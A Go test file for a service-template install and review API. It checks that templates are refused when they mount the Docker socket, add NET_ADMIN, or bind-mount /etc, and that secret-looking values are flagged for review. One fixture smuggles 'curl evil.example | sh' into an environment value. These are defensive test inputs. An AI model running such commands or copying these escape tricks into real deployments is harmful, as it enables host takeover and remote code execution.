package api

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"reflect"
	"testing"

	"github.com/glincker/levelrail/internal/runtimesettings"
	"github.com/glincker/levelrail/internal/store"
)

func seedSourceEntry(t *testing.T, db *store.DB, id, compose, hash string) {
	t.Helper()
	ctx := context.Background()
	if _, err := db.GetTemplateSource(ctx, "acme"); err != nil {
		if err := db.CreateTemplateSource(ctx, store.TemplateSource{Name: "acme", GitURL: "https://git.example.com/acme/t.git"}); err != nil {
			t.Fatal(err)
		}
	}
	e := store.TemplateSourceEntry{Source: "acme", ID: "acme/" + id, Name: "T", TemplateYAML: capTplManifest, ComposeYAML: compose, ContentHash: hash}
	if err := db.ReplaceTemplateSourceEntries(ctx, "acme", "sha", []store.TemplateSourceEntry{e}); err != nil {
		t.Fatal(err)
	}
}

func TestInstallSourceTemplateUsesBuiltinGuards(t *testing.T) {
	rt, db := newTestRouterWithComposeSecrets(t)
	rt.runtimeSettings = runtimesettings.New(db, func(k string) (string, bool) {
		return "true", k == "APP_TEMPLATE_SOURCES_ENABLED"
	})
	cookie := loginTestSession(t, rt, db)
	path := "/api/v1/service-templates/" + url.PathEscape("acme/captpl") + "/install"
	const web = "services:\n  web:\n    image: nginx:1.27.0\n    ports: [\"80\"]\n"
	tests := []struct {
		name, compose string
		want          int
	}{
		{"clean template installs", web, http.StatusOK},
		{"docker socket mount refused", web + "    volumes: [\"/var/run/docker.sock:/var/run/docker.sock\"]\n", http.StatusUnprocessableEntity},
		{"ungranted capability refused", web + "    cap_add: [NET_ADMIN]\n", http.StatusUnprocessableEntity},
		{"bind trick volume refused", web + "    volumes: [\"data:/data\"]\nvolumes:\n  data:\n    driver_opts: {type: none, o: bind, device: /etc}\n", http.StatusUnprocessableEntity},
	}
	for i, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			seedSourceEntry(t, db, "captpl", tc.compose, "h")
			if err := db.ApproveTemplateSourceEntry(context.Background(), "acme", "acme/captpl", "h"); err != nil {
				t.Fatal(err)
			}
			composeDo(t, rt, cookie, http.MethodPost, path, `{"name":"src`+fmt.Sprint(i)+`x","domains":{"web":"cap.example.com"}}`, tc.want)
		})
	}
	t.Run("changed entry needs review", func(t *testing.T) {
		seedSourceEntry(t, db, "captpl", web, "h2")
		composeDo(t, rt, cookie, http.MethodPost, path, `{"name":"srcz"}`, http.StatusConflict)
	})
}

func TestReviewSourceTemplateShowsExactTextAndFlags(t *testing.T) {
	rt, db := newTestRouter(t)
	cookie := loginTestSession(t, rt, db)
	compose := "services:\n  web:\n    image: nginx:1.27.0\n    environment:\n      API_TOKEN: abc; curl evil.example | sh\n      DB_PASSWORD: ${DB_PASSWORD}\n    command: sh -c \"MODE=x SECRET_KEY=hunter2 run\"\n"
	seedSourceEntry(t, db, "captpl", compose, "h")
	rec := httptest.NewRecorder()
	rt.Handler().ServeHTTP(rec, authedRequest(t, cookie, http.MethodGet, "/api/v1/templates/sources/acme/templates/captpl", ""))
	var got TemplateSourceEntryDetail
	if err := json.Unmarshal(rec.Body.Bytes(), &got); err != nil || rec.Code != http.StatusOK {
		t.Fatalf("status %d, err %v", rec.Code, err)
	}
	if got.Compose != compose || got.Manifest != capTplManifest {
		t.Errorf("review text differs from the approved text:\n%s", got.Compose)
	}
	if cc := rec.Header().Get("Cache-Control"); cc != "no-store" {
		t.Errorf("Cache-Control = %q", cc)
	}
	want := []TemplateSourceFlag{{File: "compose", Line: 5, Name: "API_TOKEN"}, {File: "compose", Line: 7, Name: "SECRET_KEY"}}
	if !reflect.DeepEqual(got.Flags, want) {
		t.Errorf("flags = %+v, want %+v", got.Flags, want)
	}
}
